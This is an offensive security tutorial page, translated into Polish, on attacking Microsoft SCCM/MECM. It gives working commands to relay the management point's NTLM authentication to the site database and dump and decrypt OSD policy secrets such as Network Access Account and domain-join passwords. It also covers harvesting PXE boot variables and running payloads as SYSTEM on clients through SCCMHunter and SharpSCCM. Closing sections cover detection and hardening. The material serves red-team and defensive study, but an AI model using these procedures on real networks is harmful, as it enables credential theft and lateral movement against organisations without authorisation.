# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>Nadużycia SCCM / MECM: sekrety zasad i wykonywanie poleceń na kliencie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>W skrócie
Wymuszając na **punkcie zarządzania (MP) programu System Center Configuration Manager (SCCM)** uwierzytelnienie przez SMB/RPC i **przekazując dalej** poświadczenia jego konta komputera NTLM do **bazy danych witryny (MSSQL)** , uzyskuje się uprawnienia `smsdbrole_MP` / `smsdbrole_MPUserSvc`.  Te role pozwalają wywoływać zestaw procedur składowanych, które udostępniają obiekty blob zasad **wdrażania systemu operacyjnego (OSD)** (poświadczenia konta dostępu do sieci, zmienne sekwencji zadań itp.).  Obiekty blob są zakodowane szesnastkowo i zaszyfrowane, ale można je zdekodować i odszyfrować za pomocą **PXEthief**, uzyskując jawny tekst z sekretami.<sup>[[2]](#references)</sup>

Ogólny przebieg ataku:
1. Odnajdź MP i bazę danych witryny ↦ nieuwierzytelniony punkt końcowy HTTP `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Uruchom `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Wymuś uwierzytelnienie MP za pomocą **PetitPotam**, PrinterBug, DFSCoerce itp.
4. Połącz się przez serwer proxy SOCKS za pomocą `mssqlclient.py -windows-auth`, używając przekazanego konta **<DOMAIN>\\<MP-host>$** .
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (lub `MP_GetPolicyBodyAfterAuthorization`)
6. Usuń BOM `0xFFFE`, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Sekrety, takie jak `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` itp., można odzyskać bez ingerowania w PXE ani klientów.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Enumerowanie nieuwierzytelnionych punktów końcowych MP
Rozszerzenie ISAPI MP **GetAuth.dll** udostępnia kilka parametrów, które nie wymagają uwierzytelnienia (chyba że witryna działa wyłącznie w trybie PKI):<sup>[[1]](#references)</sup>

| Parametr | Cel |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Zwraca klucz publiczny certyfikatu podpisującego witrynę oraz identyfikatory GUID urządzeń **Wszystkie nieznane komputery** z architekturą *x86* / *x64* . |
| `MPLIST` | Wyświetla listę wszystkich punktów zarządzania w witrynie. |
| `SITESIGNCERT` | Zwraca certyfikat podpisujący witrynę główną (pozwala zidentyfikować serwer witryny bez LDAP). |

Pobierz identyfikatory GUID, które będą pełnić funkcję **clientID** w późniejszych zapytaniach do bazy danych:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Przekaż konto komputera MP do MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Po uruchomieniu wymuszania uwierzytelnienia powinien pojawić się komunikat podobny do tego:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Identyfikowanie zasad OSD za pomocą procedur składowanych
Połącz przez proxy SOCKS (domyślnie port 1080):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Przełącz się na bazę danych **CM_<SiteCode>** (użyj 3-cyfrowego kodu lokacji, np. `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Znajdowanie identyfikatorów GUID nieznanych komputerów (opcjonalnie)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Wyświetlanie przypisanych zasad
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Każdy wiersz zawiera `PolicyAssignmentID`,`Body` (szesnastkowo), `PolicyID`, `PolicyVersion`.

Skup się na zasadach:
* **NAAConfig**  – dane logowania do konta dostępu do sieci
* **TS_Sequence** – zmienne sekwencji zadań (OSDJoinAccount/Password)
* **CollectionSettings** – mogą zawierać konta używane do uruchamiania

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Pobieranie pełnej treści
Jeśli masz już `PolicyID` i `PolicyVersion`, możesz pominąć wymóg podania clientID, używając:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> WAŻNE: W SSMS zwiększ wartość „Maksymalna liczba pobieranych znaków” (>65535), w przeciwnym razie obiekt blob zostanie obcięty.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Dekodowanie i odszyfrowywanie obiektu blob
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Przykład odzyskanych sekretów:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Istotne role i procedury SQL
Po przekazaniu logowanie jest mapowane na:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Te role udostępniają dziesiątki uprawnień EXEC; najważniejsze z nich wykorzystywane w tym ataku to:

| Procedura składowana | Cel |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Wyświetlanie zasad zastosowanych do `clientID`. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Zwracanie pełnej treści zasady. |
| `MP_GetListOfMPsInSiteOSD` | Zwracana przez ścieżkę `MPKEYINFORMATIONMEDIA`. |

Pełną listę można wyświetlić za pomocą:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Pozyskiwanie nośników rozruchowych PXE (SharpPXE)
* **Odpowiedź PXE przez UDP/4011**: wyślij żądanie rozruchu PXE do punktu dystrybucji skonfigurowanego dla PXE. Odpowiedź proxyDHCP ujawnia ścieżki rozruchowe, takie jak `SMSBoot\\x64\\pxe\\variables.dat` (zaszyfrowana konfiguracja) i `SMSBoot\\x64\\pxe\\boot.bcd`, a także opcjonalny zaszyfrowany blok klucza.<sup>[[4]](#references)</sup>
* **Pobierz pliki rozruchowe przez TFTP**: użyj zwróconych ścieżek, aby pobrać `variables.dat` przez TFTP (bez uwierzytelniania). Plik jest niewielki (kilka KB) i zawiera zaszyfrowane zmienne nośnika.
* **Odszyfruj lub złam**:
  - Jeśli odpowiedź zawiera klucz deszyfrujący, przekaż go do **SharpPXE** , aby bezpośrednio odszyfrować `variables.dat`.
  - Jeśli klucz nie zostanie podany (nośnik PXE chroniony niestandardowym hasłem), SharpPXE generuje skrót zgodny z **Hashcatem** w formacie `$sccm$aes128$...` do łamania offline. Po odzyskaniu hasła odszyfruj plik.
* **Przetwórz odszyfrowany XML**: zmienne w postaci jawnego tekstu zawierają metadane wdrożenia SCCM (**URL punktu zarządzania**, **kod lokacji**, identyfikatory GUID nośnika i inne identyfikatory). SharpPXE przetwarza je i wyświetla gotowe do uruchomienia polecenie **SharpSCCM** z uzupełnionymi parametrami GUID/PFX/lokacji, które można wykorzystać w dalszych działaniach.
* **Wymagania**: wystarczy łączność sieciowa z nasłuchującym PXE (UDP/4011) i TFTP; uprawnienia administratora lokalnego nie są potrzebne.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Uruchamianie kodu przez klienta SCCM w celu ruchu bocznego

Jest to **nadużycie uprawnień do legalnego wdrażania**, a nie luka w SCCM umożliwiająca dostęp bez uwierzytelniania: operator musi już mieć rolę pozwalającą wdrażać aplikacje lub tworzyć/zatwierdzać skrypty klienckie (albo kontrolować komponent lub konto z takimi uprawnieniami). Wynikowe uruchomienie może odbywać się jako zalogowany użytkownik lub jako `SYSTEM`, co sprawia, że przejęta płaszczyzna sterowania SCCM stanowi skuteczne narzędzie do ruchu bocznego o poważnych konsekwencjach.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Skrypty klienckie za pomocą SCCMHunter

Po połączeniu z serwerem lokacji za pomocą [SCCMHunter](https://github.com/garrettfoster13/sccmhunter) ustal identyfikator zasobu SCCM celu, przejdź do jego kontekstu i prześlij skrypt PowerShell. Narzędzie może utworzyć, zatwierdzić, uruchomić i pobrać wynik tymczasowego skryptu SCCM, a następnie go usunąć; w lokacjach, które zabraniają autorowi zatwierdzania własnego skryptu, wymagane są osobne poświadczenia do zatwierdzania.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

Typowa hierarchia procesów po stronie klienta to `CcmExec.exe -> PowerShell.exe`. Jeśli skrypt zapisuje dane przez `$env:USERPROFILE`, a wynik trafia do katalogu `C:\Windows\System32\config\systemprofile` lub jego podkatalogu, oznacza to, że wybranym kontekstem wykonania był `SYSTEM`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Wdrażanie aplikacji za pomocą SharpSCCM

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) może utworzyć tymczasową aplikację/wdrożenie dla urządzenia i uruchomić polecenie, ścieżkę lokalną lub ścieżkę UNC. `-s` wybiera kontekst `SYSTEM`; bez tej opcji polecenie `exec` domyślnie działa jako zalogowany użytkownik. Ścieżka musi być już dostępna dla wybranego celu/kontekstu.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

Uruchamianie aplikacji ma inną hierarchię procesów niż funkcja skryptów klienckich. `CcmExec.exe` odbiera zasady i używa `CITaskMgr.dll` do wysłania asynchronicznego lokalnego żądania WMI; już uruchomiony proces `WmiPrvSE.exe`, hostujący dostawcę SCCM, tworzy proces. W konsekwencji detektor ograniczony do `CcmExec.exe -> PowerShell.exe` nie wykryje uruchamiania aplikacji wdrożonych tą metodą.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

Żądanie zawiera `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` i `SessionId`. `AppProvider.dll` odczytuje te dane wejściowe, rozpoznaje synclet wdrożenia i dociera do `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`; następnie opakowanie SCCM w `ccmcore.dll` tworzy proces. To wyjaśnia, dlaczego jako proces nadrzędny ładunku jest rejestrowany `WmiPrvSE.exe`, a nie `CcmExec.exe`.<sup>[[7]](#references)</sup>

> **Wskazówka dotycząca inżynierii wstecznej:** w 64-bitowym wywołaniu COM zdekompilowanym jako `(**(code **)(*services + 0xc8))(services, ...)` podziel przesunięcie bajtowe przez rozmiar wskaźnika: `0xc8 / 8 = 25`. Odwzorowanie slotu 25 w `IWbemServices` wskazuje na `ExecMethodAsync`, które natychmiast zwraca wynik, podczas gdy WMI przekazuje żądanie do dostawcy.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Wykrywanie aplikacji i uruchamiania pakietów

Koreluj **ładowanie modułów z tworzeniem procesów**, zamiast polegać wyłącznie na nazwach procesów nadrzędnych. Gdy telemetria Sysmon Image Load jest włączona, znajdź instancje `WmiPrvSE.exe`, które ładują `C:\Windows\CCM\AppProvider.dll`, a następnie połącz `ProcessGuid` tego procesu z późniejszymi zdarzeniami tworzenia procesów, w których `ParentProcessGuid` ma tę samą wartość. Pogrupuj obrazy procesów potomnych i wiersze poleceń na różnych punktach końcowych: ładunek widoczny tylko na kilku klientach warto potraktować priorytetowo w porównaniu z powszechnym programem uruchamiającym wdrożenie. Rzadkość jest heurystyką, a nie dowodem — zdarzają się legalne, jednorazowe wdrożenia, a przeciwnik może wdrożyć ładunek na dużą skalę.<sup>[[7]](#references)</sup>

Uwzględnij te martwe pola podczas tworzenia profilu bazowego:<sup>[[7]](#references)</sup>

- Aplikacja x86 może powodować zdarzenie `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application`, zamiast bezpośrednio uruchamiać proces potomny aplikacji.
- Wdrożenie **pakietu** może całkowicie pominąć `WmiPrvSE.exe`: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Wdrożenie aplikacji może celowo uruchamiać PowerShell, generując zdarzenie `WmiPrvSE.exe -> PowerShell.exe`; rejestrowanie bloków skryptu PowerShell (identyfikator zdarzenia `4104`) nadal jest przydatne do odzyskiwania treści skryptu.

Na klientach zbieraj plik `C:\Windows\CCM\Logs\AppEnforce.log`, aby uzyskać szczegółowe informacje o wymuszaniu instalacji/odinstalowania aplikacji. Plik `execmgr.log` rejestruje natomiast pakiety i sekwencje zadań, dlatego podczas wykrywania zagrożeń w ścieżkach wdrażania aplikacji i pakietów zbieraj oba pliki.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Wykrywanie i wzmacnianie zabezpieczeń
1. **Monitoruj logowania MP** – logowanie dowolnego konta komputera MP z adresu IP innego niż adres jego hosta ≈ przekaźnik.<sup>[[1]](#references)</sup>
2. Włącz **rozszerzoną ochronę uwierzytelniania (EPA)** w bazie danych witryny (`PREVENT-14`).
3. Wyłącz nieużywany NTLM, wymuś podpisywanie SMB, ogranicz RPC (
   te same środki zaradcze, które stosuje się przeciwko `PetitPotam`/`PrinterBug`).
4. Zabezpiecz komunikację MP ↔ DB za pomocą IPSec / wzajemnego TLS.
5. **Ogranicz ekspozycję PXE** – ogranicz zaporą UDP/4011 i TFTP do zaufanych sieci VLAN, wymagaj haseł PXE i generuj alerty przy pobieraniu przez TFTP plików `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Zobacz także
* Podstawy przekazywania NTLM:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Nadużycia MSSQL i działania po eksploatacji:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Źródła
- [1] [Chcę rozmawiać z twoim kierownikiem: kradzież sekretów za pomocą przekaźników Management Point](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 i ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [Łowca SCCM](https://github.com/garrettfoster13/sccmhunter)
- [7] [Ujawnianie sposobu wykonywania aplikacji przez SCCM](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [metoda IWbemServices::ExecMethodAsync](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Odwołanie do pliku dziennika — Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
